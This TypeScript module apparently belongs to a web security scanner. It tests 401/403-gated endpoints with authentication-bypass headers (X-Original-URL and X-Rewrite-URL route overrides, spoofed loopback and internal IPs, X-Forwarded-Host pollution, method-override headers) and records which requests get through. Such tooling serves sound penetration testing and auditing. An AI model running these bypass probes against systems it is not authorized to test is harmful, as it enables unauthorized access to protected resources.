import { differential, type Variant } from "../strategies/differential.js";
import { writeJson } from "../core/artifacts.js";
import type { Verdict } from "../core/verdict.js";

/** Auth-header bypass family: route-override headers (X-Original-URL /
 *  X-Rewrite-URL — classic ASP.NET frontend-router bypass), internal-IP
 *  spoofing (X-Custom-IP-Authorization, X-Forwarded-For loopback),
 *  X-Forwarded-Host pollution, and method-tunneling overrides
 *  (X-HTTP-Method-Override etc.) on endpoints the recon already found
 *  to be auth-gated (401/403). This file declares the header sets and maps
 *  the engine's verdicts onto the frozen verdict enum; the baseline (the
 *  gated request itself + the origin's soft-404 shape), the variant loop,
 *  admissibility and case records come from strategies/differential. */

export interface HeaderBypassInput {
  /** URLs that returned 401/403 anonymously (auth_probe output or manual). */
  readonly urls: string[];
  readonly outputRoot: string;
  readonly cookie?: string;
  readonly headers?: Record<string, string>;
  readonly proxy?: string;
  readonly timeoutMs?: number;
  readonly maxUrls?: number;
}

export interface HeaderBypassResult {
  readonly probed: number;
  readonly attempts: {
    url: string;
    technique: string;
    headerName: string;
    baseline: number;
    tampered: number;
    verdict: "bypassed" | "no-change" | "softer-error" | "shell-suspect";
    note?: string;
  }[];
  readonly bypasses: { url: string; technique: string; headerName: string; baseline: number; tampered: number; note?: string }[];
  readonly artifacts: { path: string; bytes: number }[];
}

/** Each technique: one header set. */
const TECHNIQUES: { name: string; headers: Record<string, string> }[] = [
  { name: "aspnet-original-url", headers: { "x-original-url": "/" } },
  { name: "aspnet-rewrite-url", headers: { "x-rewrite-url": "/" } },
  { name: "aspnet-original-url-self", headers: { "x-original-url": "" } },
  { name: "custom-ip-authz-localhost", headers: { "x-custom-ip-authorization": "127.0.0.1" } },
  { name: "custom-ip-authz-internal", headers: { "x-custom-ip-authorization": "10.0.0.1" } },
  { name: "xff-localhost", headers: { "x-forwarded-for": "127.0.0.1" } },
  { name: "xff-internal", headers: { "x-forwarded-for": "10.0.0.1" } },
  { name: "xff-xorigin-internal", headers: { "x-forwarded-for": "10.0.0.1", "x-originating-ip": "10.0.0.1", "x-remote-ip": "10.0.0.1", "x-remote-addr": "10.0.0.1", "x-client-ip": "10.0.0.1" } },
  { name: "xfh-pollution", headers: { "x-forwarded-host": "localhost" } },
  { name: "xfh-internal", headers: { "x-forwarded-host": "127.0.0.1" } },
  { name: "method-override-put", headers: { "x-http-method-override": "PUT" } },
  { name: "method-override-delete", headers: { "x-http-method-override": "DELETE" } },
  { name: "method-override-post", headers: { "x-method-override": "POST" } },
  { name: "method-override-query", headers: {} }, // handled via ?_method= below
];

const GATED = new Set([401, 403]);

/** Engine verdict → the frozen enum.
 *  - bypassed: judge hit (2xx whose CONTENT is real — not a login page, soft-404
 *    fallback, denied-ish 200, WAF page or SPA shell)
 *  - shell-suspect: judge shell-page
 *  - softer-error: judge error/denied on a status OTHER than 401/403 and different
 *    from the baseline (module rule: the header reached a code path the plain request never did)
 *  - no-change otherwise (same wall, login redirect, soft-404, denied-ish 200, WAF, transport error) */
const toVerdict = (j: Verdict, status: number, baseline: number): { verdict: HeaderBypassResult["attempts"][number]["verdict"]; note?: string } => {
  if (j.kind === "hit") return { verdict: "bypassed", note: j.confidence === "confirmed" ? undefined : `probable: ${j.evidence}` };
  if (j.reason === "shell-page") return { verdict: "shell-suspect", note: j.evidence };
  // A transport failure (status 0) is not a server code path — never "softer".
  if (status > 0 && (j.reason === "error" || j.reason === "denied") && status !== baseline && !GATED.has(status)) return { verdict: "softer-error", note: j.reason };
  return { verdict: "no-change", note: j.reason };
};

const variants = (headers: Record<string, string> | undefined): Variant[] => TECHNIQUES.map((t) => ({
  name: t.name,
  mutate: (spec) => {
    if (t.name !== "method-override-query") return { ...spec, headers: { ...headers, ...t.headers } };
    const u = new URL(spec.url); u.searchParams.set("_method", "PUT");
    return { ...spec, url: u.toString(), headers: { ...headers } };
  },
  describe: (spec) => `${spec.method ?? "GET"} ${spec.url} [${t.name}]`,
}));

export const probeHeaderBypass = async (input: HeaderBypassInput): Promise<HeaderBypassResult> => {
  const urls = input.urls.slice(0, input.maxUrls ?? 20);
  const attempts: HeaderBypassResult["attempts"] = [];
  const bypasses: HeaderBypassResult["bypasses"] = [];

  for (const url of urls) {
    const r = await differential(
      { url, method: "GET", headers: input.headers, identity: { kind: "cookie", value: input.cookie } },
      variants(input.headers),
      {
        outputRoot: input.outputRoot,
        artifactName: "header_bypass.json",
        proxy: input.proxy,
        timeoutMs: input.timeoutMs ?? 8000,
        // The gated request is the unchanged reference; the origin's soft-404 page explains a 200 that is not a bypass.
        baseline: { unchanged: true, soft: true },
      },
    );
    const baseline = r.baseline?.status ?? 0;
    if (!GATED.has(baseline)) continue; // only gated endpoints: nothing to bypass
    for (const c of r.cases) {
      if (c.status === 0) continue; // transport failure: not an attempt (as before)
      const t = TECHNIQUES.find((x) => x.name === c.variant)!;
      const headerName = Object.keys(t.headers)[0] ?? "?_method=";
      const { verdict, note } = toVerdict(c.verdict, c.status, baseline);
      attempts.push({ url, technique: t.name, headerName, baseline, tampered: c.status, verdict, note });
      if (verdict === "bypassed") bypasses.push({ url, technique: t.name, headerName, baseline, tampered: c.status, note });
    }
  }

  // The engine wrote per-URL case records under the same name; the file's final content is the module's document.
  const artifact = await writeJson(input.outputRoot, "header_bypass.json", { probed: urls.length, attempts, bypasses });
  return { probed: urls.length, attempts, bypasses, artifacts: [artifact] };
};
